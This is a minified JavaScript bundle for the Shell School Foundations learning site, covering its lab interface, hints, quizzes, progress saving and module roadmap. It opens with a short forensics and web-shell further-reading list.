<h2>Further reading</h2>
<ul>
<li><a href="https://csrc.nist.gov/pubs/sp/800/86/final" target="_blank" rel="noopener noreferrer">NIST SP 800-86: Integrating Forensic Techniques into Incident Response</a></li>
<li><a href="https://attack.mitre.org/techniques/T1505/003/" target="_blank" rel="noopener noreferrer">MITRE ATT&amp;CK T1505.003: Web Shell</a></li>
</ul>
`,module:"02-linux-101"}]}];var xt=e=>`${e.module}/${e.id}`,Jn=(e,t)=>{let o=kt.find(n=>n.id===e);return o&&[o,o.labs.find(n=>n.id===t)]},Ot=(e,t)=>e.labs[e.labs.indexOf(t)+1]??kt[kt.indexOf(e)+1]?.labs[0]??null,Vn={sun:'<circle cx="12" cy="12" r="4"/><path d="M12 2v2M12 20v2M4.9 4.9l1.4 1.4M17.7 17.7l1.4 1.4M2 12h2M20 12h2M6.3 17.7l-1.4 1.4M19.1 4.9l-1.4 1.4"/>',moon:'<path d="M21 12.8A9 9 0 1 1 11.2 3 7 7 0 0 0 21 12.8z"/>'};function to(){let e=()=>`<svg viewBox="0 0 24 24" width="18" height="18" fill="none" stroke="currentColor" stroke-width="1.8" stroke-linecap="round" stroke-linejoin="round" aria-hidden="true">${document.documentElement.dataset.theme==="light"?Vn.sun:Vn.moon}</svg>`,t=i("button.ib",{type:"button",ariaLabel:"Switch between dark and light",title:"Dark or light",html:e(),onClick:()=>{let o=document.documentElement.dataset.theme==="light"?"dark":"light";document.documentElement.dataset.theme=o;try{localStorage.setItem("ss-theme",o)}catch{}t.innerHTML=e()}});return t}function Zn(){let e=i("button.ib",{type:"button",ariaLabel:"Sound",title:"Sound on or off",onClick:()=>{zt(!ut()),dispatchEvent(new Event("ss-sound"))}}),t=()=>e.replaceChildren(ae(ut()?"sound":"mute",18));return t(),addEventListener("ss-sound",t),e}var Xn=(e="https://shellschool.net/")=>i("a.brand",{href:e},i("span.glyph",{},">_"),i("span.bt",{},"Shell",i("span.school",{},"School")));function Lo(e){if(e.machine==="ws"){let s=Kn(e.world);return s.vfs.exists(s.home+"/Downloads")&&(s.hexDir=s.home+"/Downloads"),e.world?.infected&&(s.hexDir=s.home+"/AppData/Roaming/Updater"),s}let t=Bn(e.world??{}),o=e.user??"learner",n=t.users[o].home;for(let s of e.files??[])s.link?t.vfs.put(s.path,{type:"l",target:s.link,owner:s.owner??o}):t.vfs.put(s.path,{type:s.dir?"d":"f",bin:s.binary||void 0,data:s.b64?atob(s.b64):s.binary?s.content.replace(/%NOISE(\d*)%/g,(r,a)=>Oe(300,+a||1)):s.content??"",owner:s.owner??o,group:s.group,mode:s.mode?parseInt(s.mode,8):void 0,mtime:t.now()-(s.age??1)*864e5});for(let s of e.procs??[])t.procs.add(s);return e.conns&&(t.net.conns=e.conns),{skin:"linux",...t,user:o,home:n,userLabel:o,start:e.start,history:[...e.history??[]],assoc:{},places:[["Home",n],["Documents",n+"/Documents"],["Downloads",n+"/Downloads"],["Logs","/var/log"],["Computer","/"]],missing:e.world?.missing??[],banner:e.banner}}var ir=e=>`${Math.floor(e/60)}:${String(Math.ceil(e%60)).padStart(2,"0")}`;function Qn(e,t,o,n){let s=xt(o),r=()=>ue.lab(s),a=r(),l=Date.now(),d="mission",c=null,h=null,p=null,u=null,m=!1,f=[],w=i("section.mission",{ariaLabel:"Mission"}),g=i("div.m-body"),y=i("div.stage"),b=i("div"),C=t.labs.indexOf(o),H=i("div.m-tabs",{role:"tablist"},[["mission","Mission"],["lesson","Lesson"],["quiz","Quiz"]].map(([B,Z])=>i("button",{type:"button",role:"tab","data-k":B,onClick:()=>te(B)},Z))),A=i("button.ib",{type:"button",title:"Full screen",ariaLabel:"Full screen",onClick:()=>document.fullscreenElement?document.exitFullscreen():e.requestFullscreen?.()},ae("max",18)),P=i("div.pane-sw",{role:"group",ariaLabel:"View"},[["m","Mission"],["d","Computer"]].map(([B,Z])=>i("button",{type:"button","data-p":B,onClick:()=>_(B)},Z))),_=B=>{R.dataset.pane=B;for(let Z of P.children)Z.classList.toggle("on",Z.dataset.p===B);B==="d"&&requestAnimationFrame(()=>c?.arrange(!1))},G=i("div.split",{role:"separator",ariaOrientation:"vertical",ariaLabel:"Resize the mission panel",tabIndex:0,onKeydown:B=>{let Z={ArrowLeft:-24,ArrowRight:24}[B.key];Z&&(j(w.offsetWidth+Z),B.preventDefault())},onPointerdown:B=>{let Z=w.offsetWidth;B.preventDefault(),$e(B,{threshold:1,cursor:"col-resize",move:ee=>j(Z+ee)})},onDblclick:()=>j(372)}),j=B=>{B=He(B,290,Math.min(620,innerWidth*.55)),w.style.flexBasis=B+"px";try{localStorage.setItem("ss-panel",B)}catch{}},O=()=>c.ask({title:"Reset this lab?",body:"The computer goes back to how it was, and your objectives in this lab are cleared. Your best score stays.",ok:"Reset",danger:!0,run:()=>{let B=r();B.done={},B.opened=0,B.walk=!1,ue.save(),v(),te("mission")}}),S=i("header.lab-h",{},i("a.brand",{href:"#/",title:"All modules"},i("span.glyph",{},">_"),i("span.bt",{},"Shell",i("span.school",{},"School"))),i("div.crumb-l",{},i("a",{href:"#/"},"Foundations"),i("span",{},"/"),i("a.cm",{href:`#/m/${t.id}`},t.title),i("span.cm",{},"/"),i("b",{},`${C+1}. ${o.title}`)),P,i("div.lab-t",{},i("button.btn.sm.ghost",{type:"button",onClick:()=>O()},ae("reset",15),i("span",{},"Reset")),Zn(),to(),A));w.append(H,g),y.append(b);let R=i("div.lab",{},S,i("div.lab-m",{},w,G,y));K(e).append(R);try{let B=+localStorage.getItem("ss-panel");B&&!Se()&&(w.style.flexBasis=He(B,290,innerWidth*.55)+"px")}catch{}_("m");function v(B){f.forEach(clearTimeout),f=[],h&&(h.stopped=!0),c?.destroy(),p=Lo(o.desktop),h=new $t(o,p,r().done),c=new Mt(b,{skin:p.skin,apps:o.desktop.apps,machine:p,onReset:O}),c.ctx0={state:h,lab:o},c.onReboot=()=>v(!0),h.on((ee,...re)=>{if(!m){if(ee==="check"){let se=r();se.done={...h.done},se.at=Date.now(),ue.save(),V("good"),I(re[0]),u=null,d==="mission"&&E(re[0].id)}else if(ee==="solved")T();else if(ee==="egg")q(re[0]);else if(ee==="open-link")M(re[0]);else if(ee==="set")for(let[se,ye]of Yn)ye.on===re[0]&&(ye.v===void 0?re[1]||re[1]===0:ye.v===re[1])&&k(500,()=>q(se))}});let Z=()=>{if(m)return;for(let re of o.desktop.open??[])c.open(re);Se()&&c.wm.focus(c.wm.wins[0]??null,!1);let ee=o.desktop.notify;ee&&!B&&k(1600,()=>c.notify(ee.title,ee.body,{icon:ee.icon??"report",ms:15e3})),h.poke()};k(B||ve()?0:260,Z),B||he(b,[{opacity:0},{opacity:1}],{duration:350})}let k=(B,Z)=>{let ee=setTimeout(()=>!m&&Z(),B);return f.push(ee),ee},I=B=>{R.dataset.pane==="d"&&Se()&&c.notify("Objective done",B.title.replace(/[`*]/g,""),{ms:3e3})};function q(B){let Z=Qe[B];if(!Z)return;let ee=ue.egg(B);if(!ee&&Z.on)return;V("rabbit");let re=Object.keys(ue.data.eggs).filter(se=>Qe[se]).length;c.notify(ee?`Rabbit hole ${re} of ${Object.keys(Qe).length}: ${Z.t}`:Z.t,Z.x,{kind:"rabbit",ms:14e3,action:Z.l&&{label:Z.l[0]+" (new tab)",run:()=>window.open(Z.l[1],"_blank","noopener,noreferrer")}})}function M(B){let Z;try{Z=new URL(B)}catch{return}if(!/^https?:$/.test(Z.protocol))return;let ee=/dQw4w9WgXcQ/.test(B);V("open"),c.ask({title:"Open this link?",body:i("div",{},"It leaves the simulated computer and opens a real page in a new tab. Always read the address first:",i("code.url",{},Z.protocol+"//",i("b",{},Z.host),Z.pathname+Z.search)),ok:"Open in a new tab",icon:"guide",run:()=>{window.open(B,"_blank","noopener,noreferrer"),ee&&q("rick")},no:()=>ee&&q("rick")})}let $=()=>{let B=r();return Math.min(100,o.hints.slice(0,B.opened??0).reduce((Z,ee)=>Z+ee.cost_points,0)+(B.walk?40:0))};function E(B){let Z=r(),ee=Z.done,re=o.checks.filter(Te=>!ee[Te.id]),se=u??re.find(Te=>!Te.after||ee[Te.after])?.id,ye=!re.length,qe=(o.checks.length-re.length)/o.checks.length,Fe=o.checks.map((Te,so)=>{let ct=!!ee[Te.id],je=Te.id===se&&!ct,et=i("li",{class:`${ct?"ok":""} ${je?"on":""}`,"data-c":Te.id},i("button.o-h",{type:"button",ariaExpanded:String(je),onClick:()=>{ct||(u=Te.id,E())}},i("span.o-n",{},ct?ae("check",15):so+1),i("span.o-t",{html:Te.titleHtml})),je&&i("div.o-b",{},Te.detailHtml&&i("p",{html:Te.detailHtml}),Te.type!=="simulated_state"&&W(Te)));return Te.id===B&&he(et.firstChild.firstChild,[{transform:"scale(.3)"},{transform:"scale(1.25)"},{transform:"none"}],{duration:380}),et}),no=g.scrollTop;K(g).append(i("div.m-in",{},i("h1",{},o.title),i("p.m-sum",{},o.summary),i("div.m-meta",{},i("span",{},o.difficulty[0].toUpperCase()+o.difficulty.slice(1)),i("span",{},`About ${o.estimated_minutes} minutes`),i("span",{},`${o.checks.length-re.length} of ${o.checks.length} done`)),i("div.bar-p",{role:"progressbar",ariaValueNow:Math.round(qe*100),ariaLabel:"Progress"},i("i",{style:{width:qe*100+"%"}})),ye&&F(),i("ol.objs",{},Fe),!ye&&U(),i("p.sim",{},"Everything here is simulated and fictional. Use these skills only on systems you own or have written permission to test."))),g.scrollTop=B||u?no:0,B&&g.querySelector("li.on")?.scrollIntoView({block:"nearest",behavior:ve()?"auto":"smooth"}),u&&g.querySelector("li.on input")?.focus({preventScroll:!0})}function W(B){let Z=B.type==="flag_submitted",ee=i("input",{type:"text",spellcheck:!1,autocomplete:"off",autocapitalize:"off",placeholder:Z?"SHELLSCHOOL{...}":B.prompt??"Your answer",ariaLabel:Z?"Flag":B.prompt??"Your answer"}),re=i("small.a-f",{role:"status"});return i("form.ans",{onSubmit:se=>{if(se.preventDefault(),!ee.value.trim())return ee.focus();h.answer(B,ee.value)||(V("bad"),ee.classList.add("bad"),re.textContent=Z?"That is not the flag. Copy all of it, with the brackets.":B.wrong??"Not that. Look again, or open a hint.",he(ee,[{translate:"0"},{translate:"-5px"},{translate:"5px"},{translate:"0"}],{duration:200}),ee.select())}},i("div",{},ee,i("button.btn.sm.pri",{type:"submit"},"Check")),re)}let z=null;function U(){let B=r(),Z=B.opened??0;z=i("div.hints",{},i("h2",{},"Hints"));let ee=o.hints.slice(0,Z).map(se=>i("div.hint",{},ae("bulb",17),i("p",{html:se.html})));z.append(...ee);let re=o.hints[Z];if(re){let se=i("button.btn.sm",{type:"button",onClick:()=>{r().opened=Z+1,ue.save(),V("tick"),E(),z.scrollIntoView({block:"nearest"})}});se.wait=re.unlocks_after_seconds,se.label=`Show hint ${Z+1} of ${o.hints.length} (-${re.cost_points} points)`,z.append(se),z.btn=se,x()}else B.walk||z.append(i("button.btn.sm",{type:"button",onClick:()=>{r().walk=!0,ue.save(),E(),z.scrollIntoView({block:"nearest"})}},"Show the full walkthrough (-40 points)"));return B.walk&&z.append(i("div.walk",{},i("h3",{},"Walkthrough"),i("div.md",{html:o.walk}))),z}let x=()=>{let B=z?.btn;if(!B?.isConnected&&B?.textContent||!B)return;let Z=B.wait-(Date.now()-l)/1e3;B.disabled=Z>0,B.textContent=Z>0?`${B.label.split(" (")[0]}: unlocks in ${ir(Z)}`:B.label},N=setInterval(x,500);function F(){let B=r(),Z=Ot(t,o);return i("div.win-c",{},i("b",{},"Lab complete"),i("p",{},`Score ${B.best??100-$()} out of 100.${B.quiz?` Quiz ${B.quiz[0]} of ${B.quiz[1]}.`:""}`),i("div",{},Z&&i("a.btn.sm.pri",{href:`#/m/${Z.module}/${Z.id}`},"Next: "+Z.title),!B.quiz&&i("button.btn.sm",{type:"button",onClick:()=>te("quiz")},"Take the quiz"),i("button.btn.sm",{type:"button",onClick:()=>te("lesson")},"Read the lesson")))}function T(){let B=r(),Z=100-$();B.best=Math.max(B.best??0,Z),B.solved??=Date.now(),ue.save(),k(350,()=>V("win")),d!=="mission"?te("mission"):E(),g.scrollTop=0,D(),k(500,()=>c.notify("Lab complete",`You scored ${Z} out of 100.`,{ms:9e3,action:Ot(t,o)&&{label:"Next lab",run:()=>n(`#/m/${Ot(t,o).module}/${Ot(t,o).id}`)}}))}function D(){if(ve())return;let B=w.getBoundingClientRect(),Z=["#34e27a","#4fc3f7","#ffc14d","#ff86b0","#b79bff"];for(let ee=0;ee<46;ee++){let re=i("i.conf",{style:{left:B.left+B.width/2+"px",top:B.top+190+"px",background:Z[ee%5]}});R.append(re);let se=Math.random()*6.28,ye=90+Math.random()*210;he(re,[{transform:"none",opacity:1},{transform:`translate(${Math.cos(se)*ye}px,${Math.sin(se)*ye-80}px) rotate(${Math.random()*500}deg)`,opacity:1,offset:.6},{transform:`translate(${Math.cos(se)*ye*1.15}px,${Math.sin(se)*ye+160}px) rotate(${Math.random()*900}deg)`,opacity:0}],{duration:1300+Math.random()*500,easing:"cubic-bezier(.15,.7,.4,1)"}).then(()=>re.remove())}}function Y(){let B=i("div.md",{html:o.lessonHtml});for(let ee of B.querySelectorAll("table"))for(let re of ee.querySelectorAll("tbody td:first-child"))re.classList.add("k");let Z=Object.entries(o.standards??{}).flatMap(([,ee])=>ee);K(g).append(i("div.m-in",{},i("h1",{},o.title),B,Z.length?i("div.std",{},i("b",{},"Maps to "),Z.join(", ")):"")),g.scrollTop=0}function J(){let B=o.quiz,Z={},ee=i("div.m-in");K(g).append(ee),g.scrollTop=0;let re=i("div.q-r",{role:"status"});ee.append(i("h1",{},"Quick check"),i("p.m-sum",{},`${B.length} questions. You can try again as often as you like.`),...B.map((se,ye)=>{let qe=i("fieldset.q",{},i("legend",{},i("span",{html:`${ye+1}. ${se.promptHtml}`}))),Fe=i("p.q-x");return se.optionsHtml.forEach((no,Te)=>{let so=i("button.q-o",{type:"button",onClick:()=>{if(Z[ye]!==void 0)return;Z[ye]=Te;let ct=Te===se.correct;if(V(ct?"good":"bad"),[...qe.querySelectorAll(".q-o")].forEach((je,et)=>{je.disabled=!0,et===se.correct?je.classList.add("good"):et===Te&&je.classList.add("bad")}),Fe.innerHTML=`<b>${ct?"Right.":"Not quite."}</b> ${se.explHtml}`,Object.keys(Z).length===B.length){let je=B.filter((os,ns)=>Z[ns]===os.correct).length,et=r();(!et.quiz||je>et.quiz[0])&&(et.quiz=[je,B.length]),ue.save(),re.append(i("b",{},`${je} of ${B.length} right`),i("button.btn.sm",{type:"button",onClick:J},"Try again"))}}},i("i",{},"ABCD"[Te]),i("span",{html:no}));qe.append(so)}),qe.append(Fe),qe}),re)}function te(B){d=B;for(let Z of H.children){let ee=Z.dataset.k===B;Z.classList.toggle("on",ee),Z.setAttribute("aria-selected",ee)}({mission:E,lesson:Y,quiz:J})[B]()}return v(),te("mission"),a.seen??=Date.now(),ue.data.last=s,ue.save(),globalThis.__lab={get state(){return h},get desk(){return c},get machine(){return p},lab:o,boot:v},()=>{m=!0,clearInterval(N),f.forEach(clearTimeout),h.stopped=!0,p.tracer&&clearInterval(p.tracer.timer),c.destroy()}}var _o=[[3,"Linux administration","Services, cron, logs and SSH"],[4,"Windows 101","Registry, services, users and PowerShell"],[5,"Bash and PowerShell scripting","Let the computer do the boring part"],[6,"Python for security","Write your own small tools"],[7,"Virtualisation, containers and cloud","Computers inside computers"],[8,"Networking fundamentals","OSI, TCP/IP, IP addresses, subnetting and ARP"],[9,"TCP, UDP and ports","And the three-way handshake"],[10,"DNS, DHCP, NAT and routing","How a packet finds its way"],[11,"Common protocols","FTP, SSH, SMTP, SMB, SNMP, LDAP and RDP"],[12,"Packet analysis","Read traffic like a book"],[13,"Firewalls, VPNs and proxies","And other network devices"],[14,"HTTP in depth","Methods, headers and status codes"],[15,"Cookies, sessions and tokens","With JWT, same-origin policy and CORS"],[16,"HTML, JavaScript and DevTools","What the browser is doing"],[17,"Web architecture","Clients, servers, APIs and app servers"],[18,"Databases and SQL","Ask a database good questions"],[19,"Security concepts","The CIA triad, threats and risk"],[20,"Cryptography","Hashing, encryption, TLS and certificates"],[21,"Authentication and access control","Passwords, MFA, OAuth and IAM"],[22,"OWASP Top 10","And secure coding"],[23,"Vulnerability management","CVE, CVSS, patching and scanners"],[24,"Frameworks and careers","ATT&CK, the kill chain, PTES and NIST"],[25,"Pentest methodology","Scoping, ethics, law and reporting"],[26,"Git and GitHub","Version control for security work"],[27,"Text and data wrangling","grep, sed, awk, jq and regex"],[28,"Active Directory","And Windows domains"],[29,"Secure SDLC and threat modelling","STRIDE and data flow diagrams"],[30,"Security operations","SOC, SIEM, logging and triage"],[31,"Compliance and standards","ISO 27001, PCI DSS, SOC 2, GDPR and DPDP"],[32,"Toolkit and lab hygiene","Notes, tools and OPSEC"]];var Et=kt.flatMap(e=>e.labs),Tt=e=>!!ue.peek(xt(e))?.solved,lr=e=>Object.keys(ue.peek(xt(e))?.done??{}).length,Io=e=>i("header.top",{},i("div.wrap",{},Xn(),i("nav",{},i("a",{href:"#/",class:e==="home"?"on":""},"Foundations"),i("a",{href:"#/commands",class:e==="cmds"?"on":""},"Commands"),i("a.hide-s",{href:"https://discord.gg/6eKJEcJVRJ",target:"_blank",rel:"noopener"},"Discord"),i("a.hide-s",{href:"https://github.com/shellschool/shellschool-foundations",target:"_blank",rel:"noopener"},"GitHub"),to()))),Po=()=>i("footer.foot",{},i("div.wrap",{},i("p",{},"All computers, companies, people and data in these labs are fictional and simulated. Authorised testing only."),i("p",{},i("a",{href:"https://shellschool.net/"},"shellschool.net"),i("a",{href:"https://shellschool.net/terms.html"},"Terms"),i("a",{href:"https://shellschool.net/privacy.html"},"Privacy"),i("a",{href:"https://shellschool.net/disclaimer.html"},"Disclaimer"),i("a",{href:"mailto:hello@shellschool.net"},"hello@shellschool.net"))));function es(e,t,o){let n=Et.filter(Tt).length,s=Et.find(O=>xt(O)===ue.data.last),r=s&&!Tt(s)?s:Et.find(O=>!Tt(O))??Et[0],a=!n&&!s,l=null,d=i("div"),c=i("div.live",{},i("div.live-s",{},d),i("p",{},Se()?"This computer works. Tap it and type a command.":"This computer works. Type a command, drag a window to an edge, or right-click the desktop.")),h=i("section.hero",{},i("div.wrap",{},i("div.hero-t",{},i("h1",{},"Learn how computers work by taking one apart."),i("p",{},"Foundations is where every Shell School track starts. Each lab gives you a complete simulated computer, with working tools, a working terminal and a problem worth solving. It is free, and there is nothing to install."),i("div.cta",{},i("a.btn.pri.big",{href:`#/m/${r.module}/${r.id}`},a?"Start the first lab":n===Et.length?"Play a lab again":`Continue: ${r.title}`),i("a.btn.big",{href:"#/commands"},"Command reference")),!a&&i("p.sofar",{},`${n} of ${Et.length} labs complete`)),c)),p=kt.map(O=>{let S=O.labs.filter(Tt).length;return i("section.mod",{id:O.id},i("div.mod-h",{},i("div",{},i("h2",{},O.title),i("p",{},O.summary)),i("div.mod-s",{},i("b",{},`${S} / ${O.labs.length}`),i("div.bar-p",{},i("i",{style:{width:S/O.labs.length*100+"%"}})),i("small",{},`About ${Math.round(O.labs.reduce((R,v)=>R+v.estimated_minutes,0)/60)} hours in total`))),i("ol.labs",{},O.labs.map((R,v)=>{let k=ue.peek(xt(R)),I=lr(R);return i("li",{},i("a",{href:`#/m/${O.id}/${R.id}`,class:Tt(R)?"ok":I?"part":""},i("span.ln",{},Tt(R)?ae("check",18):v+1),i("span.lt",{},i("b",{},R.title),i("small",{},R.summary)),i("span.la",{ariaHidden:"true"},R.desktop.apps.slice(0,4).map(q=>Ke(q,24))),i("span.lm",{},Tt(R)?`Score ${k.best}`:I?`${I} of ${R.checks.length}`:`${R.estimated_minutes} min`)))})))}),u=i("section.plan",{id:"plan"},i("h2",{},"Coming next"),i("p.lead",{},`${_o.length} more modules are being built, in this order. Each opens here when every lab in it has been played and tested.`),i("ol",{},_o.map(([O,S,R])=>i("li",{value:O},i("span",{},O),i("div",{},i("b",{},S),i("small",{},R)))))),m=Object.entries(Qe),f=m.filter(([O])=>ue.data.eggs[O]).length,w=i("section.holes",{id:"rabbit-holes"},i("h2",{},"Rabbit holes"),i("p.lead",{},`Every module hides a few detours: odd files, cursed commands and true stories. You have found ${f} of ${m.length}.`),i("ul",{},m.map(([O,S])=>{let R=ue.data.eggs[O];return i("li",{class:R?"got":""},ae(R?"rabbit":"search",20),i("div",{},i("b",{},R?S.t:`Module ${S.m}`),i("small",{},R?S.l?i("a",{href:S.l[1],target:"_blank",rel:"noopener noreferrer"},S.l[0]):S.x:S.clue)))}))),g=Object.keys(ke).filter(O=>ue.data.cmds[O]).length,y=i("input",{type:"file",accept:".json,application/json",hidden:!0,onChange:async()=>{try{ue.import(await y.files[0].text()),V("good"),t("#/",!0)}catch{b.textContent="That file is not a Shell School progress file.",V("bad")}}}),b=i("small",{role:"status"}),C=!1,H=i("section.you",{},i("div",{},i("h2",{},`${g} of ${Object.keys(ke).length} commands used`),i("p.lead",{},"Every Linux command you run in a lab counts here."),i("ul.cats",{},qt.map(O=>{let S=Object.entries(ke).filter(([,v])=>v.cat===O),R=S.filter(([v])=>ue.data.cmds[v]).length;return i("li",{},i("span",{},O),i("div.bar-p",{},i("i",{style:{width:R/S.length*100+"%"}})),i("small",{},`${R} / ${S.length}`))})),i("a.btn.sm",{href:"#/commands"},"Open the reference")),i("div",{},i("h2",{},"Your progress stays with you"),i("p.lead",{},"No account. Everything is saved in this browser only. To move to another computer, save a file here and load it there."),i("div.cta",{},i("button.btn.sm",{type:"button",onClick:()=>{i("a",{href:URL.createObjectURL(new Blob([ue.export()],{type:"application/json"})),download:"shellschool-foundations-progress.json"}).click(),b.textContent="Saved to your downloads."}},"Save to a file"),i("button.btn.sm",{type:"button",onClick:()=>y.click()},"Load a file"),i("button.btn.sm.warnb",{type:"button",onClick:O=>{if(!C){C=!0,O.currentTarget.textContent="Click again to erase everything";return}ue.wipe(),t("#/",!0)}},"Erase")),y,b));K(e).append(Io("home"),i("main",{},h,i("div.wrap",{},p,w,H,u)),Po());let A=Lo({machine:"linux",banner:!1}),P=new $t({checks:[],flags:[]},A);l=new Mt(d,{skin:"linux",apps:["terminal","files","guide"],machine:A,onReset:()=>t("#/",!0)}),l.ctx0={state:P,lab:{checks:[]}},P.on((O,S)=>{O==="egg"&&Qe[S]&&(ue.egg(S),V("rabbit"),l.notify(Qe[S].t,Qe[S].x,{kind:"rabbit"})),O==="open-link"&&l.notify("A link",S,{action:{label:"Open in a new tab",run:()=>window.open(S,"_blank","noopener,noreferrer")}})});let _=scrollY,G=()=>{if(!l||l.dead)return;if(!Se()){let S=l.open("files");if(S){let R=l.wm.area();Object.assign(S,{x:R.x+R.w*.34,y:R.y+22,w:Math.min(430,R.w*.62),h:Math.min(290,R.h*.62)}),l.wm.place(S)}}let O=l.open("terminal");if(O&&!Se()){let S=l.wm.area(),R=Math.min(270,S.h*.6);Object.assign(O,{x:S.x+22,y:S.y+S.h-R-78,w:Math.min(500,S.w*.72),h:R}),l.wm.place(O)}document.activeElement?.blur?.(),scrollTo(0,_),j(O)},j=O=>{let S=0,R="ls -l",v=O?.el.querySelector(".t-in"),k=A.sh?.term;if(!k||!v)return;let I=()=>{!k.el.isConnected||document.activeElement===v||l.dead||(S<R.length?(k.setLine(R.slice(0,++S)),setTimeout(I,90)):setTimeout(()=>{document.activeElement!==v&&k.el.isConnected&&k.enter()},350))};setTimeout(I,900)};return requestAnimationFrame(G),o?requestAnimationFrame(()=>document.getElementById(o)?.scrollIntoView()):scrollTo(0,0),()=>{l.destroy(),l=null}}Lt();var Ro=document.getElementById("app"),oo=null;function ts(e,t){location.hash===e&&t?Do():location.hash=e}function Do(){oo?.(),oo=null;let[,e,t,o]=location.hash.split("/");if(document.body.className="",e==="m"&&o){let n=Jn(t,o);if(n?.[1]){document.title=`${n[1].title} | Shell School`,document.body.className="in-lab",scrollTo(0,0),oo=Qn(Ro,n[0],n[1],ts);return}}if(e==="commands"){document.title="Linux command reference | Shell School";let n=Co(null);t&&n.show(decodeURIComponent(t)),K(Ro).append(Io("cmds"),i("main.wrap.ref",{},i("h1",{},"Linux command reference"),i("p.lead",{},`${Object.keys(ke).length} commands with their options and examples. All of them work in the lab terminal.`),n.el),Po()),scrollTo(0,0);return}document.title="Foundations | Shell School",oo=es(Ro,ts,e==="m"?t:null)}addEventListener("hashchange",Do);Do();
